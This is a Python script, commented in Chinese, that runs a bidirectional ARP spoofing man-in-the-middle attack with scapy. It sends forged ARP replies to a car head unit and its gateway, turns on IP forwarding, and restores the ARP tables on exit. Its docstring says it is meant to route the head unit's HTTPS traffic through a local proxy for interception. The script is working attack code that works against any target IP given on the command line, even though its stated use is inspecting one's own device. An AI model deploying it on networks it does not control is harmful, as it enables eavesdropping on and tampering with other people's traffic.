#!/usr/bin/env python3
"""
ARP 中间人：让车机的流量经过 Mac（同 WiFi 且车机不能改 DNS 时使用）

原理：
  1. 持续给车机发伪造 ARP 应答："网关 192.168.0.1 的 MAC 是 Mac 的 MAC"
  2. 持续给网关发伪造 ARP 应答："车机 192.168.0.101 的 MAC 是 Mac 的 MAC"
  3. 于是车机↔网关的双向流量都经过 Mac，由 Mac 开启 IP 转发
  4. 配合 pf 规则把车机的 tcp/443 重定向到本机代理，实现拦截

只针对指定车机 IP，不影响局域网其他设备。
停止时（Ctrl+C）自动发正确 ARP 应答恢复双方 ARP 表。

用法:
    sudo .venv/bin/python mac_arp.py --target 192.168.0.101 --gateway 192.168.0.1 --iface en0
"""
import argparse
import signal
import subprocess
import sys
import time

from scapy.all import ARP, Ether, sendp, getmacbyip

running = True


def get_mac(ip):
    """优先从系统 ARP 表读（无需 BPF 权限），失败再用 scapy（需 root）。"""
    try:
        out = subprocess.check_output(["arp", "-n", ip], text=True, stderr=subprocess.DEVNULL)
        for token in out.split():
            if token.count(":") == 5:
                return token
    except Exception:
        pass
    return getmacbyip(ip)


def spoof(target_ip, target_mac, gateway_ip, gateway_mac, iface):
    """双向欺骗：告诉 target 网关是本机 MAC，告诉网关 target 是本机 MAC。"""
    local_mac = get_mac_local(iface)
    # 给车机：网关 IP -> 本机 MAC
    sendp(Ether(dst=target_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=local_mac,
                                      pdst=target_ip, hwdst=target_mac),
          iface=iface, verbose=False)
    # 给网关：车机 IP -> 本机 MAC
    sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=target_ip, hwsrc=local_mac,
                                       pdst=gateway_ip, hwdst=gateway_mac),
          iface=iface, verbose=False)


def restore(target_ip, target_mac, gateway_ip, gateway_mac, iface, count=5):
    """发正确的 ARP 应答，恢复双方 ARP 表。"""
    for _ in range(count):
        sendp(Ether(dst=target_mac) / ARP(op=2, psrc=gateway_ip, hwsrc=gateway_mac,
                                          pdst=target_ip, hwdst=target_mac),
              iface=iface, verbose=False)
        sendp(Ether(dst=gateway_mac) / ARP(op=2, psrc=target_ip, hwsrc=target_mac,
                                           pdst=gateway_ip, hwdst=gateway_mac),
              iface=iface, verbose=False)
        time.sleep(0.3)


def get_mac_local(iface):
    out = subprocess.check_output(["ifconfig", iface], text=True)
    for line in out.splitlines():
        if "ether" in line:
            return line.split("ether")[1].strip().split()[0]
    raise RuntimeError(f"无法获取 {iface} 的 MAC")


def enable_forwarding():
    subprocess.run(["sysctl", "-w", "net.inet.ip.forwarding=1"],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="车机 IP，如 192.168.0.101")
    ap.add_argument("--gateway", required=True, help="网关 IP，如 192.168.0.1")
    ap.add_argument("--iface", default="en0", help="网卡接口（默认 en0）")
    ap.add_argument("--interval", type=float, default=2.0, help="欺骗间隔秒数")
    args = ap.parse_args()

    print(f"[arp] 目标车机: {args.target}")
    print(f"[arp] 网    关: {args.gateway}")
    print(f"[arp] 本机接口: {args.iface}  MAC: {get_mac_local(args.iface)}")

    target_mac = get_mac(args.target)
    gateway_mac = get_mac(args.gateway)
    if not target_mac or not gateway_mac:
        print("[ERROR] 无法解析 MAC 地址。请确认车机已连 WiFi，且已 arping 过：")
        print(f"        ping -c 1 {args.target} && ping -c 1 {args.gateway}")
        sys.exit(1)
    print(f"[arp] 车机 MAC: {target_mac}")
    print(f"[arp] 网关 MAC: {gateway_mac}")

    enable_forwarding()
    print("[arp] 已开启 IP 转发")

    def handler(sig, frame):
        global running
        running = False

    signal.signal(signal.SIGINT, handler)
    signal.signal(signal.SIGTERM, handler)

    print("[arp] 开始 ARP 欺骗（Ctrl+C 停止并自动恢复）...")
    rounds = 0
    try:
        while running:
            spoof(args.target, target_mac, args.gateway, gateway_mac, args.iface)
            rounds += 1
            if rounds % 10 == 0:
                print(f"[arp] 已发送 {rounds} 轮欺骗（{int(rounds * args.interval)}s），"
                      f"车机 {args.target} -> 本机 MAC {get_mac_local(args.iface)}", flush=True)
            time.sleep(args.interval)
    finally:
        print("[arp] 恢复 ARP 表...")
        restore(args.target, target_mac, args.gateway, gateway_mac, args.iface)
        print("[arp] 已恢复")


if __name__ == "__main__":
    main()
